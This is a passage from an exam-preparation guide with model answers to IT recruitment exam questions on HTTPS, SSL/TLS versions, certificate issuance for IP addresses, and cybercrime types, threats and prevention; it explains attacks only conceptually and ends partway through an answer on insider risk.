4. **Difference between HTTP and HTTPs.** *[PGCB Assistant Engineer (CSE) 17.05.2024 compact it 398 (ET: BUET)]*

Answer:

   | Point | HTTP | HTTPS |
   |---|---|---|
   | Full form | HyperText Transfer Protocol | HyperText Transfer Protocol Secure |
   | Security | None — data travels in plain text | Encrypted with SSL/TLS |
   | Port | 80 | 443 |
   | Certificate | Not required | SSL/TLS certificate from a CA required |
   | Data readable if intercepted | Yes | No |
   | Server authentication | None | Certificate proves the server's identity |
   | Data integrity | Not protected | Protected — tampering is detected |
   | Browser indication | "Not secure" warning | Padlock icon |
   | Speed | Marginally faster | Slightly slower due to encryption, though HTTP/2 and TLS 1.3 have largely closed the gap |
   | SEO | Ranked lower by search engines | Ranked higher |
   | Suitable for | Nothing sensitive; largely obsolete | All modern websites |

   What HTTPS adds
   - Confidentiality — an attacker sniffing the network sees only ciphertext.
   - Authentication — the certificate proves you are talking to the real bank, not an impostor.
   - Integrity — content cannot be modified in transit, which also blocks ISP ad injection.

   - Practical note: HTTPS is now the default. Browsers mark plain HTTP pages as "Not secure", and HSTS makes browsers refuse to downgrade a site to HTTP once it has been seen over HTTPS.

   HTTP against HTTPS
   ![The TLS handshake that HTTPS performs before any HTTP request is sent](images/ssl-handshake-gfg.webp)

   ***HTTP** — port 80, plain text, anyone on the path can read or alter it, no server authentication. **HTTPS** — port 443, the same HTTP carried inside TLS, so the traffic is encrypted, the server is authenticated by a CA-issued certificate, and tampering is detected. The visible difference is a padlock; the real difference is the handshake above. (Diagram: GeeksforGeeks, "SSL/TLS Handshake".)*

5. **(গ) HTTP ও HTTPS প্রোটোকলের মধ্যে সুরক্ষার দিক থেকে কোনটি কার্যকর?** *[প্রাসঙ্গিক টেকনিক্যাল, বিষয় কোড: ১০৫, মান: ৮০ - পাসপোর্ট অফিস সহকারী প্রোগ্রামার এক্সাম: ২০২৪]*

Answer: HTTPS is effective from a security standpoint; HTTP provides no security at all.

   Why HTTPS is secure
   - Encryption — SSL/TLS encrypts everything, so an attacker sniffing the network sees only unreadable ciphertext. Passwords, card numbers and personal data are protected.
   - Authentication — the server presents a certificate issued by a trusted Certificate Authority, proving it really is the claimed site. This prevents an attacker from impersonating a bank.
   - Integrity — a message authentication code detects any alteration in transit, so content cannot be modified or injected.

   Why HTTP is not secure
   - Everything travels in plain text. Anyone on the same Wi-Fi, or any router along the path, can read passwords and messages directly.
   - There is no server verification, so a man-in-the-middle can impersonate the site.
   - Content can be modified in transit without detection.

   Practical consequence
   - Any page that accepts a login, payment or personal information MUST use HTTPS. Using HTTP for such a page is a direct security failure, not merely a shortcoming.
   - Browsers now display "Not secure" on HTTP pages, and HSTS prevents downgrade once a site is known to support HTTPS.

   - Conclusion: HTTPS is the only acceptable choice for a modern website. HTTP survives only for non-sensitive static content, and even there it is being phased out.

6. **Write down the basic differences of the following:**
   **(ii) TLS 1.2 vs. 1.3** *[Rupali Bank Ltd. Assistant Network Engineer 04.11.2023 compact it 535 (ET: MIST)]*

   Answer:

   | Point | TLS 1.2 (2008) | TLS 1.3 (2018) |
   |---|---|---|
   | Handshake round trips | 2-RTT | 1-RTT, and 0-RTT for session resumption |
   | Connection speed | Slower | Noticeably faster, especially on high-latency links |
   | Cipher suites supported | Around 37, many weak | Only 5, all strong AEAD suites |
   | Weak algorithms | Still permits RSA key exchange, CBC mode, SHA-1, MD5, RC4 | All removed |
   | Forward secrecy | Optional | Mandatory for every session |
   | Encryption modes | CBC, AEAD and others | AEAD only — AES-GCM and ChaCha20-Poly1305 |
   | Handshake encryption | Handshake is mostly in clear text | Most of the handshake is encrypted |
   | Downgrade attacks | Possible (FREAK, Logjam, POODLE) | Protected by design |
   | Renegotiation | Supported, and a known attack surface | Removed entirely |

   Why forward secrecy matters most
   - In TLS 1.2 with RSA key exchange, an attacker who records traffic today and later steals the server's private key can decrypt ALL of that recorded traffic retrospectively.
   - TLS 1.3 mandates ephemeral key exchange, so each session has its own key that is discarded afterwards. Stealing the server's private key does not decrypt past sessions.

   - Practical recommendation: enable TLS 1.3, keep TLS 1.2 for compatibility with older clients, and disable TLS 1.0 and 1.1 entirely — PCI DSS already requires this.

7. **What is SSL, TLS, and HTTPs?** *[Ministry of Land Assistant Maintenance Engineer 2023 compact it 594 (ET: N/A)]*

Answer:

   SSL (Secure Sockets Layer)
   - The original cryptographic protocol for securing network communication, developed by Netscape in 1995.
   - Versions: SSL 2.0 and SSL 3.0 — both are now broken and deprecated (POODLE attack against SSL 3.0).
   - The name persists in everyday usage even though the actual protocol is no longer used.

   TLS (Transport Layer Security)
   - The successor to SSL, standardised by the IETF in 1999. TLS 1.0 was essentially SSL 3.1.
   - Versions: TLS 1.0 and 1.1 (deprecated), TLS 1.2 and TLS 1.3 (current and secure).
   - Provides encryption, authentication through certificates, and integrity.
   - Works at the transport layer, so it secures any application protocol placed on top of it.

   HTTPS (HyperText Transfer Protocol Secure)
   - Not a separate protocol — it is simply HTTP running inside a TLS tunnel, on port 443 instead of 80.
   - The browser and server first perform a TLS handshake to establish an encrypted channel, then exchange ordinary HTTP messages inside it.

   Relationship
   ```
   SSL  →  (evolved into)  →  TLS
   HTTP + TLS  =  HTTPS
   ```

   - Other protocols secured the same way: FTPS (FTP over TLS), SMTPS, IMAPS, and LDAPS. In each case the plain protocol is wrapped in TLS.

   The handshake
   ![The SSL/TLS handshake: client hello, server hello with its certificate, key exchange, change cipher spec, and finished messages, after which the session is encrypted with a symmetric key](images/ssl-handshake-gfg.webp)

   ***SSL** (Secure Sockets Layer) was the original protocol for encrypting a TCP connection; it is obsolete and all its versions are now considered broken. **TLS** (Transport Layer Security) is its successor and what every "SSL certificate" actually uses today — TLS 1.2 and 1.3. **HTTPS** is simply HTTP running inside a TLS connection, on port 443. The handshake authenticates the server by certificate, agrees a **symmetric session key** using asymmetric cryptography, and then all data is carried under that fast symmetric key. (Diagram: GeeksforGeeks, "SSL/TLS Handshake".)*

8. **Attacker steals private key of website that uses transport layer security and remains undetected what can be done with private key?** *[Combined Bank Assistant Programmer 09.06.2023 compact it 493 (ET: N/A)]*

Answer: A stolen TLS private key is a catastrophic compromise. What the attacker can do depends on which key exchange the server uses.

   (a) Impersonate the website — always possible
   - The attacker can set up a server that presents the genuine certificate and prove possession of the matching private key.
   - Browsers will show a valid padlock with no warning, because the certificate is real.
   - Combined with DNS spoofing or a MITM position, this produces a perfect phishing site indistinguishable from the real bank.

   (b) Decrypt recorded traffic — only WITHOUT forward secrecy
   - If the server uses RSA key exchange (TLS 1.2 with an RSA cipher suite), the session key is encrypted with the server's public key. Anyone holding the private key can recover the session key and decrypt any traffic they recorded — including traffic captured months ago.
   - If the server uses ephemeral Diffie-Hellman (ECDHE), which gives forward secrecy, past sessions CANNOT be decrypted, because the session keys were never derived from the long-term private key. This is exactly why TLS 1.3 makes forward secrecy mandatory.

   (c) Active man-in-the-middle in real time
   - With the private key, the attacker can terminate TLS connections, read and modify traffic, and re-encrypt onward — undetectable by the user in either case.

   (d) Forge digital signatures
   - Sign data as the organisation, which may allow code signing abuse or forged authentication tokens.

   Immediate response required
   - Revoke the certificate at once through the CA, so OCSP and CRL mark it invalid.
   - Generate a new key pair and obtain a new certificate.
   - Investigate the breach to determine how the key was taken and what else is compromised.
   - Enable forward secrecy (ECDHE-only cipher suites) so a future key theft cannot decrypt past traffic.
   - Store private keys in an HSM, so the key material can never be exported in the first place.

   - The key lesson: certificate revocation is slow and imperfectly honoured by clients, so prevention through HSM storage and forward secrecy matters far more than the response.

9. **(a) Write the full form of those: (i) SSL (ii) TSL** *[BITAC Assistant Maintenance Engineer (ICT) 2021 compact it 819 (ET: BUET)]*


Answer:

   - **(i) SSL — Secure Sockets Layer.** The original protocol for encrypted network communication, developed by **Netscape in 1995**. Every version of SSL is now **deprecated and insecure**, and browsers refuse to use it.
   - **(ii) TLS — Transport Layer Security.** The successor to SSL, standardised by the **IETF** in 1999. (The question writes "TSL", which is a transposition of TLS.) **TLS 1.2 and TLS 1.3** are the current secure versions.

   The relationship between the two names
   - They are the **same protocol family**. When SSL 3.0 was handed from Netscape to the IETF for standardisation, the name was changed to TLS, and the version counter restarted — so **TLS 1.0 is effectively SSL 3.1**.
   - In everyday speech people still say "SSL certificate" and "SSL" when they mean TLS. The certificate is the same object either way; only the protocol that uses it has moved on.

   What both provide

| Service | How |
|---|---|
| **Encryption** | a symmetric cipher (AES, ChaCha20) protects the data, so it cannot be read in transit |
| **Authentication** | an **X.509 digital certificate** signed by a trusted CA proves the server really is who it claims to be |
| **Integrity** | a MAC, or AEAD such as AES-GCM, detects any modification of the data |

   Version history

| Protocol | Year | Status |
|---|---|---|
| SSL 1.0 | — | never released; flawed |
| SSL 2.0 | 1995 | **broken**, prohibited (RFC 6176) |
| SSL 3.0 | 1996 | **broken** by the POODLE attack, prohibited (RFC 7568) |
| TLS 1.0 | 1999 | deprecated in 2021 |
| TLS 1.1 | 2006 | deprecated in 2021 |
| **TLS 1.2** | 2008 | secure, still very widely used |
| **TLS 1.3** | 2018 | **current best practice** |

   What TLS 1.3 improved
   - The handshake needs only **one round trip** instead of two, so connections open faster.
   - All old and weak options — RC4, 3DES, MD5, SHA-1, static RSA key exchange — were **removed**, not merely discouraged.
   - **Forward secrecy is mandatory**: a fresh ephemeral key per session, so stealing the server's private key later does not decrypt yesterday's recorded traffic.

   Points to note
   - The one-line answer: **SSL = Secure Sockets Layer (obsolete); TLS = Transport Layer Security (its secure successor).**
   - **HTTPS** is simply HTTP carried over TLS, on port 443.

10. **(b) Which IP address may have secured via SSL and publicly by the Certificate Authority(CA). If secured Write Yes or otherwise No.** *[BITAC Assistant Maintenance Engineer (ICT) 2021 compact it 819 (ET: BUET)]*
   1.1.1.1
   8.8.4.1
   192.168.10.2
   8.8.8.8
   172.16.8.1
   10.0.0.1

   Answer: A public Certificate Authority can issue a certificate only for a PUBLIC (routable) IP address, never for a private one.

   | IP address | Type | Certificate from a public CA? |
   |---|---|---|
   | 1.1.1.1 | Public (Cloudflare DNS) | Yes |
   | 8.8.4.1 | Public | Yes |
   | 192.168.10.2 | Private — RFC 1918 | No |
   | 8.8.8.8 | Public (Google DNS) | Yes |
   | 172.16.8.1 | Private — RFC 1918 | No |
   | 10.0.0.1 | Private — RFC 1918 | No |

   The three private IPv4 ranges (RFC 1918)
   - `10.0.0.0` – `10.255.255.255` (10.0.0.0/8)
   - `172.16.0.0` – `172.31.255.255` (172.16.0.0/12)
   - `192.168.0.0` – `192.168.255.255` (192.168.0.0/16)

   Why private IPs cannot be certified publicly
   - A CA must verify that the applicant CONTROLS the address. A private IP is used simultaneously by millions of separate networks worldwide, so ownership cannot be established and the certificate would be meaningless.
   - The CA/Browser Forum has prohibited public CAs from issuing certificates for private IPs and internal names since 2016.

   - For internal servers on private addresses, an organisation issues certificates from its own internal CA and distributes that CA's root certificate to its client machines.

11. **HTTPs কীভাবে একটি Website-এর সুরক্ষা দেয়? ব্লক ডায়াফ্রামের মাধ্যমে উত্তর দিন।** *[40th BCS 2020 compact it 971 (ET: BPSC)]*

Answer: HTTPS secures a website by wrapping ordinary HTTP inside a TLS encrypted tunnel.

    Block diagram
    ```
    HTTPS = HTTP  +  TLS/SSL

    +--------------------------------------------------+
    |  Browser / Client application                    |
    +--------------------------------------------------+
    |  HTTP layer      request and response, as usual  |
    +--------------------------------------------------+
    |  TLS / SSL layer                                 |   <- the whole
    |    - authenticates the server (certificate)      |      difference
    |    - negotiates a session key                    |
    |    - encrypts every byte above it                |
    |    - adds a MAC to detect tampering              |
    +--------------------------------------------------+
    |  TCP layer       port 443                        |
    +--------------------------------------------------+
    |  IP layer                                        |
    +--------------------------------------------------+

    What an eavesdropper on the wire can still see : the IP address and the
    server name (SNI), the timing and the volume of traffic.
    What they CANNOT see : the URL path, the headers, the cookies, the form
    data, the password, or the response body.
    ```

    The TLS handshake, step by step
    ![The SSL/TLS handshake: the client sends a ClientHello with its supported versions and cipher suites, the server replies with its chosen cipher and its certificate, the two agree a pre-master secret, both derive the session keys, and they exchange Finished messages before encrypted application data flows](images/ssl-handshake-gfg.webp)

    *The handshake does three jobs at once: it proves the server's identity through its certificate, it agrees a cipher both sides support, and it derives a shared session key — all before a single byte of real data is sent. (Diagram: GeeksforGeeks, "SSL/TLS Handshake".)*

    How it protects the website — three guarantees
    - Confidentiality (encryption) — everything after the handshake is encrypted with a symmetric session key. Anyone sniffing the network sees only ciphertext, so passwords and card numbers are safe.
    - Authentication (certificate) — the server's certificate is signed by a trusted CA, proving the site is genuine. This prevents an attacker from impersonating the bank.
    - Integrity (MAC) — each record carries a message authentication code, so any modification in transit is detected and the connection is dropped. This also blocks content and advertisement injection by an ISP.

    - Additional protection comes from HSTS, which instructs the browser never to connect to that site over plain HTTP again, defeating SSL-stripping attacks.

12. **What is the difference among threat, vulnerability and risk? Explain SSL and TLS.** *[Bangladesh Bank Assistant Maintenance Engineer 2019 compact it 1050 (ET: BUET)]*

Answer:

    (a) Threat, vulnerability and risk

    | Term | Definition | Example |
    |---|---|---|
    | Threat | A potential DANGER that could exploit a weakness and cause harm | A hacker, malware, a fire, a disgruntled employee |
    | Vulnerability | A WEAKNESS or gap in a system that a threat could exploit | Unpatched software, weak password, no firewall |
    | Risk | The potential LOSS when a threat exploits a vulnerability | Financial loss from a data breach |

    The relationship
    ```
    Risk = Threat × Vulnerability × Impact
    ```
    - If there is no vulnerability, a threat cannot cause harm. If there is no threat, a vulnerability is not exploited. Risk exists only when all three combine.

    Illustrative example
    - Threat: a burglar exists in the neighbourhood.
    - Vulnerability: the office window has no lock.
    - Risk: the probability and cost of the office being burgled.
    - You cannot remove the threat (burglars exist), but you CAN remove the vulnerability (fit a lock), which reduces the risk.

    Security response to each
    - Threat cannot usually be eliminated — it is monitored through threat intelligence.
    - Vulnerability CAN be eliminated — through patching, hardening and configuration.
    - Risk is managed — accepted, mitigated, transferred (insurance) or avoided.

    (b) SSL and TLS
    - SSL (Secure Sockets Layer) — the original encryption protocol from Netscape, 1995. All versions are now broken and prohibited.
    - TLS (Transport Layer Security) — its standardised successor. TLS 1.2 and 1.3 are the current secure versions.
    - Both provide encryption, authentication through certificates, and integrity.
    - Both work by: server presents a certificate → client verifies it against a trusted CA → both agree a symmetric session key → all data is encrypted with that key.
    - HTTPS is simply HTTP carried inside a TLS tunnel on port 443.

   Explaining both protocols
   ![The SSL/TLS handshake sequence between client and server](images/ssl-handshake-gfg.webp)

   *Keep the three terms apart: a **threat** is a possible source of harm (a hacker, a flood, a careless employee); a **vulnerability** is a weakness that the threat could use (an unpatched server, a weak password); and **risk** is the combination — the likelihood that a threat exploits a vulnerability, times the impact. No vulnerability, no risk, however many threats exist. (Diagram: GeeksforGeeks, "SSL/TLS Handshake".)*

## Cyber Crime & Security (10)

1. **সাইবার অপরাধের প্রকারভেদ পরিবেশের স্থায়িত্ব বর্ণনা করুন।** *[Assistant Programmer - Department of Immigration & Passports 15.07.2026 compact it 1464 (ET: N/A)]*

Answer: Cybercrime is any criminal activity that targets or uses a computer, network or digital device.

   Types of cybercrime

   (a) Crimes against individuals
   - Identity theft, online fraud, cyberstalking, cyberbullying, online harassment, defamation, revenge pornography, phishing.

   (b) Crimes against property
   - Hacking, data theft, ransomware, malware distribution, intellectual property theft, software piracy, credit card fraud.

   (c) Crimes against organisations
   - Data breach, DDoS attack, corporate espionage, insider data theft, business email compromise.

   (d) Crimes against government / society
   - Cyber terrorism, attacks on critical infrastructure, hacking government websites, spreading disinformation, online radicalisation.

   (e) Financial cybercrime
   - Online banking fraud, card skimming, cryptocurrency fraud, money laundering through digital channels, MFS fraud.

   Why cybercrime persists — the environmental factors that sustain it
   - Anonymity — attackers hide behind VPNs, Tor and compromised machines, so attribution is difficult.
   - No geographic boundary — the attacker sits in one country, the victim in another, and jurisdiction becomes a legal obstacle.
   - Low cost, high return — an attack toolkit costs very little; a successful ransomware campaign earns a great deal.
   - Crime as a service — ransomware-as-a-service and phishing kits let unskilled criminals operate.
   - Weak enforcement capacity — investigators, forensic laboratories and trained prosecutors are scarce, especially in developing countries.
   - Low digital literacy among victims, which keeps social engineering effective.
   - Under-reporting — organisations conceal breaches to protect reputation, so the true scale stays hidden.
   - Rapid technology change — new platforms appear faster than law and defence adapt.

   Prevention
   - Strong technical controls, public awareness campaigns, capacity building for law enforcement, up-to-date legislation, international cooperation, and mandatory breach reporting.

2. **Why is cyber security important? What are the common types of cyber threats? Explain cyber security measures.** *[Senior Officer IT (Job ID: 10225) Date: 22-05-2026 (ET: N/A)]*

Answer:

   (a) Why cyber security is important
   - Protects sensitive data — customer records, financial data, national ID information and intellectual property.
   - Prevents financial loss — direct theft, fraud, ransom payments and the far larger cost of recovery and downtime.
   - Maintains business continuity — a ransomware attack can halt an entire bank's operations.
   - Preserves trust and reputation — customers leave after a breach, and the reputational damage outlasts the technical recovery.
   - Regulatory compliance — the Bangladesh Bank ICT Security Guideline, PCI DSS and data protection rules carry penalties.
   - Protects national security — attacks on critical infrastructure such as power, banking and telecom have physical consequences.
   - Growing attack surface — cloud, mobile, remote work and IoT have expanded what must be defended.

   (b) Common types of cyber threat
   - Malware — virus, worm, trojan, ransomware, spyware, rootkit.
   - Phishing and social engineering — the entry point for most breaches.
   - DoS and DDoS — denial of availability.
   - Man-in-the-Middle — interception of communication.
   - SQL injection and XSS — web application attacks.
   - Password attacks — brute force, credential stuffing.
   - Zero-day exploits — attacks before a patch exists.
   - Insider threats — malicious or careless employees.
   - Supply chain attacks — compromise through a trusted vendor.
   - APT (Advanced Persistent Threat) — long-term stealthy intrusion, often state-sponsored.

   (c) Cyber security measures

   Technical
   - Firewall, IPS and network segmentation.
   - Antivirus and EDR on every endpoint.
   - Encryption of data at rest and in transit.
   - Multi-factor authentication and least privilege.
   - Patch management — the single most effective control.
   - Backup following the 3-2-1 rule, with tested restores.
   - SIEM with 24/7 monitoring.

   Administrative
   - Written security policy, incident response plan, business continuity and DR plan.
   - Regular VAPT and audit.
   - Vendor risk assessment.
   - Security awareness training — since most breaches begin with a person.

   Physical
   - Access control to server rooms, CCTV, environmental and fire protection.

   - Guiding principle: defence in depth. No single control is sufficient; layers are built so that the failure of one does not expose everything.

3. **Hacking a system without cracking the system, only for finding bugs and vulgarities is called?** *[BCC Assistant Programmer 11.11.2023 compact it 545 (ET: N/A)]*

Answer: It is called Ethical Hacking, and the person doing it is a White Hat Hacker or penetration tester.

   - Ethical hacking means testing a system for vulnerabilities with the owner's explicit written permission, in order to find and fix weaknesses before a criminal finds them.
   - The findings are reported to the owner, never exploited or sold.

   Related terms
   - Penetration Testing (VAPT) — a structured, authorised simulated attack.
   - Bug Bounty — a programme paying researchers for responsibly disclosed vulnerabilities.
   - Red Team — simulates a real adversary; Blue Team defends.
   - Responsible disclosure — reporting privately and giving the vendor time to patch before publishing.

   Types of hacker

   | Type | Permission | Intent | Legality |
   |---|---|---|---|
   | White hat | Yes | Improve security | Legal |
   | Grey hat | No | Usually curiosity, not malice | Illegal |
   | Black hat | No | Malicious gain | Illegal |

   - Key point: authorisation is what makes it ethical. The same technical activity without written permission is a crime, regardless of intent.
   - Certifications: CEH, OSCP, CISSP.

4. **What is Cybercrime? Cybercrime রোধে প্রয়োজনীয় পদক্ষেপ গুলো লিখ।** *[NPCBL Junior Assistant Manager (ICT) 2022 compact it 642 (ET: BUET)]*

Answer:

   (a) Cybercrime
   - Any illegal activity carried out using a computer, network or digital device — either as the tool of the crime, its target, or both.
   - Examples: hacking, data theft, online fraud, ransomware, identity theft, cyberbullying, phishing, and attacks on critical infrastructure.

   (b) Necessary steps to prevent cybercrime

   Individual level
   - Use strong unique passwords and a password manager; enable multi-factor authentication.
   - Never share OTP, PIN or password with anyone, including callers claiming to be from the bank.
   - Verify links and sender addresses before clicking; be sceptical of urgency.
   - Keep the operating system, browser and antivirus updated.
   - Avoid public Wi-Fi for banking, or use a VPN.
   - Limit what is shared on social media — it feeds social engineering.
   - Back up important data.

   Organisational level
   - Firewall, IPS, EDR, network segmentation and encryption.
   - Patch management and vulnerability scanning.
   - Least privilege and regular access review.
   - Security awareness training for all staff.
   - Incident response plan, tested backups and a DR site.
   - Regular VAPT and audit.
   - Vendor and supply chain security assessment.

   National level
   - Up-to-date cyber security legislation and specialised cyber tribunals.
   - A national CERT/CIRT for coordinated incident response.
   - Trained cyber police units and digital forensic laboratories.
   - Protection framework for Critical Information Infrastructure.
   - Public awareness campaigns.
   - International cooperation, since cybercrime crosses borders.
   - Capacity building — producing skilled cyber security professionals.

5. **What is Cyber space? Write some threats of cyber space.** *[DESCO Assistant Engineer (CSE) 10.09.2022 compact it 699 (ET: BUET)]*

Answer:

   (a) Cyberspace
   - The virtual environment created by interconnected computer networks, systems, data and users — the global domain in which digital communication, transactions and interaction take place.
   - It has no physical geography but real consequences, and it includes the internet, telecommunications networks, computer systems, embedded processors and the data they carry.

   (b) Threats in cyberspace

   Technical threats
   - Malware — virus, worm, trojan, ransomware, spyware.
   - Hacking and unauthorised access to systems and data.
   - DDoS attacks taking services offline.
   - Man-in-the-Middle interception.
   - Web application attacks — SQL injection, XSS.
   - Zero-day exploits.

   Human and social threats
   - Phishing and social engineering.
   - Identity theft.
   - Cyberbullying, cyberstalking and online harassment.
   - Misinformation and disinformation campaigns.
   - Insider threats.

   Financial threats
   - Online banking and card fraud, MFS fraud, cryptocurrency scams, digital money laundering.

   National and strategic threats
   - Cyber terrorism and attacks on critical infrastructure — power grid, banking, telecom, water.
   - Cyber espionage by state actors.
   - APT campaigns with long-term stealthy presence.
   - Cyber warfare between states.

   Privacy threats
   - Mass data collection and profiling, data breaches, surveillance, and misuse of personal information.

   - What makes cyberspace threats distinctive: attacks are cheap, anonymous, instantaneous and borderless, while defence must be continuous, expensive and comprehensive. This asymmetry is the fundamental problem of cyber security.

6. **Write the cyber security threats.** *[BARI Assistant Maintenance Engineer 26.08.2022 compact it 702 (ET: N/A)]*


Answer: The main cyber security threats, grouped by what the attacker targets.

   1. Malware threats — the target is the **machine**
   - **Virus** (attaches to a host file), **worm** (spreads by itself through a network flaw), **trojan horse** (disguised as useful software).
   - **Ransomware** — encrypts the data and demands payment; currently the most damaging threat to organisations.
   - **Spyware**, **adware**, **keylogger** — silent observation and theft of data.
   - **Rootkit** — hides itself deep in the OS so the infection cannot be seen.
   - **Botnet** — the machine is enrolled in an attacker's army and used for DDoS or spam.
   - **Cryptojacking** — the CPU is stolen to mine cryptocurrency.
   - **Fileless malware** — lives only in memory and in legitimate tools such as PowerShell, leaving nothing on disk for antivirus to scan.

   2. Social engineering threats — the target is the **person**
   - **Phishing**, **spear phishing** (aimed at one named person), **whaling** (aimed at an executive).
   - **Smishing** (SMS) and **vishing** (voice call).
   - **Pretexting**, **baiting**, **tailgating** into a secure building.
   - **Business email compromise** — impersonating a director to authorise a fraudulent payment. This causes more financial loss worldwide than any malware.

   3. Network threats — the target is the **traffic**
   - **DoS** and **DDoS**, **Man-in-the-Middle**, **ARP spoofing**, **DNS spoofing and cache poisoning**, **IP spoofing**, **MAC flooding**, **session hijacking**, **packet sniffing**, **rogue access points** and **evil twin** Wi-Fi.

   4. Application threats — the target is the **software**
   - **SQL injection**, **cross-site scripting (XSS)**, **CSRF**, **buffer overflow**, **directory traversal**, **insecure APIs**, **insecure file upload**, **broken access control**. The standard reference list is the **OWASP Top 10**.

   5. Access and credential threats — the target is the **login**
   - **Brute force**, **dictionary attack**, **credential stuffing** (reusing passwords leaked elsewhere), **rainbow tables**, **privilege escalation**, **weak or default passwords**.

   6. Advanced threats
   - **Zero-day exploits** — a flaw with no patch yet, so no defence is ready.
   - **Advanced Persistent Threats (APT)** — a long, quiet, well-funded intrusion, usually state-sponsored.
   - **Supply chain compromise** — breaking a trusted vendor or software library to reach all of its customers at once.

   7. Human and organisational threats
   - **Insider threats**, both malicious and simply careless.
   - **Shadow IT** — staff using unapproved cloud services.
   - Poor security hygiene: unpatched systems, shared accounts, no backups.
   - **Physical theft** of laptops and phones holding unencrypted data.

   8. Emerging threats
   - **IoT device compromise** — cameras and sensors with default passwords.
   - **Cloud misconfiguration** — a storage bucket accidentally left public. This is now one of the largest causes of data breaches.
   - **AI-driven attacks**: deepfake voice and video fraud, and AI-written phishing that no longer has the tell-tale bad grammar.
   - The future **quantum threat** to today's public-key cryptography, which is why "harvest now, decrypt later" collection is already happening.

   Points to note
   - The underlying pattern: technical controls have improved a great deal, so attackers increasingly target the **two weakest links — people and misconfiguration**.
   - If asked to prioritise, the three that cause the most real damage today are **ransomware**, **business email compromise** and **credential theft**.

7. **What is Vulnerability?** *[BKSP Assistant Programmer 03.12.2022 compact it 730 (ET: N/A)]*

Answer: A vulnerability is a weakness or flaw in a system, application, network, process or person that could be exploited by a threat to gain unauthorised access or cause harm.

   Types of vulnerability
   - Software — unpatched systems, coding errors such as buffer overflow, SQL injection flaws, insecure APIs.
   - Configuration — default credentials, unnecessary open ports, directory listing enabled, misconfigured cloud storage.
   - Network — unencrypted protocols, weak Wi-Fi security, flat network with no segmentation.
   - Physical — unlocked server rooms, unattended workstations, no CCTV.
   - Human — susceptibility to phishing, weak passwords, poor security awareness. This is consistently the largest category.
   - Process — no patch management, no access review, no incident response plan.

   How vulnerabilities are identified and managed
   - Vulnerability scanning (Nessus, OpenVAS, Qualys) and penetration testing.
   - CVE — a public catalogue of known vulnerabilities with unique identifiers.
   - CVSS — a scoring system from 0 to 10 rating severity, used to prioritise remediation.
   - Management cycle: identify → assess and prioritise → remediate (patch or configure) → verify → repeat.

   Relationship to threat and risk
   ```
   Risk = Threat × Vulnerability × Impact
   ```
   - A vulnerability alone causes no harm. Harm occurs only when a threat exploits it. But the vulnerability is the part an organisation can actually control — you cannot remove attackers, but you can remove the weakness they would use.

8. **What is cyber threat intelligence database? What is the use of this in corporate office network?** *[BDCCL Assistant Manager (Cyber Security) 14.10.2022 compact it 752 (ET: N/A)]*

Answer:

   (a) Cyber Threat Intelligence (CTI) database
   - A curated, continuously updated repository of information about current and emerging cyber threats — who the attackers are, what tools and techniques they use, and what technical indicators identify their activity.

   What it contains
   - IoCs (Indicators of Compromise) — malicious IP addresses, domains, URLs, file hashes, email addresses.
   - TTPs (Tactics, Techniques and Procedures) — how specific threat actors operate, commonly mapped to the MITRE ATT&CK framework.
   - Vulnerability intelligence — which CVEs are being actively exploited in the wild, which matters far more than raw CVSS score.
   - Threat actor profiles — motivation, targeting and capability.
   - Malware signatures and behaviour patterns.

   Sources
   - Commercial feeds (Recorded Future, Mandiant), open sources (MISP, AlienVault OTX, abuse.ch), government CERTs and national CIRTs, and industry sharing groups such as FS-ISAC for banks.

   (b) Use in a corporate office network

   - Proactive blocking — feed malicious IPs and domains into the firewall, proxy and DNS so known-bad destinations are blocked before any user reaches them.
   - Faster detection — the SIEM correlates internal logs against IoCs, so a compromised machine talking to a known command-and-control server is flagged immediately.
   - Patch prioritisation — thousands of CVEs exist, but intelligence identifies the handful being actively exploited. This is where limited patching effort should go first.
   - Phishing defence — known malicious sender domains and URLs are blocked at the email gateway.
   - Incident response — during an investigation, intelligence identifies the malware family and threat actor, which reveals what else to look for and how the attacker typically moves.
   - Threat hunting — analysts search proactively for TTPs associated with actors known to target their sector.
   - Risk-based decisions — knowing which actors target banks in South Asia shapes where budget and controls are placed.
   - Automated response — SOAR platforms consume intelligence and act without human delay.

   - Practical caution: intelligence is only useful if it is INTEGRATED and ACTED ON. A feed that nobody consumes into the firewall and SIEM is an expense, not a control.

9. **সাইবার অপরাধ কি? ৮টি সাইবার অপরাধ এর নাম লিখুন। সাইবার অপরাধ দূর করার জন্য ৬টি পন্থার নাম লিখুন।** *[BREB Junior Assistant Manager (ICT) 2021 compact it 948-949 (ET: N/A)]*

Answer:

   (a) Cybercrime
   - Any criminal act committed using a computer, network or digital device — where the device is the tool of the crime, the target, or both.

   (b) Eight cybercrimes
   - Hacking — unauthorised access to a computer system or network.
   - Phishing — impersonating a trusted party to steal credentials.
   - Identity theft — stealing personal information to impersonate someone.
   - Ransomware attack — encrypting a victim's data and demanding payment.
   - Online financial fraud — card fraud, banking fraud, MFS fraud.
   - Cyberbullying and online harassment — including cyberstalking and defamation.
   - Data breach / data theft — stealing confidential organisational or customer data.
   - DDoS attack — flooding a service so legitimate users cannot access it.

   Others: software piracy, cyber terrorism, child exploitation, spreading malware, and cryptocurrency fraud.

   (c) Six ways to counter cybercrime
   - Strong technical controls — firewall, antivirus and EDR, encryption, multi-factor authentication, and prompt patching.
   - Public awareness and training — since most cybercrime succeeds through social engineering rather than technical compromise.
   - Strong legislation and enforcement — up-to-date cyber law, specialised cyber tribunals, trained cyber police and digital forensic laboratories.
   - National CERT/CIRT — coordinated incident detection, response and information sharing.
   - International cooperation — cybercrime crosses borders, so mutual legal assistance and cross-border investigation are essential.
   - Regular audit, VAPT and monitoring — finding and fixing weaknesses before criminals exploit them, with 24/7 SOC monitoring.

10. **Employee causes the most risk of fraud and computer compromises- do you agree with the statement. Justify your answer.** *[Combined Bank Senior Officer (IT/ICT) 2019 compact it 1113 (ET: DU)]*

Answer: Broadly yes — but with a qualification: employees are the largest risk source, though most of that risk is NEGLIGENCE rather than malice.

    (a) Arguments supporting the statement
    - Legitimate access — employees already hold valid credentials inside the perimeter, so firewalls/IPS don't apply to them.
    - Insider knowledge — they know where data is, when monitoring is weak, and which controls to avoid; an outsider must discover all this.
    - Trust — their activity looks normal, so detection is far harder than for an external intruder.
    - Phishing entry point — most breaches begin with an employee clicking a link; the attacker is external, but the employee is the door.
    - Negligence at scale — weak/reused passwords, credential sharing, lost devices, misdirected email, unauthorised cloud use.
    - Privileged users (admins/DBAs) can bypass application controls and erase the logs that would record it.
    - Departing employees — theft is common before resignation; orphaned accounts often stay active.

    (b) Qualifications
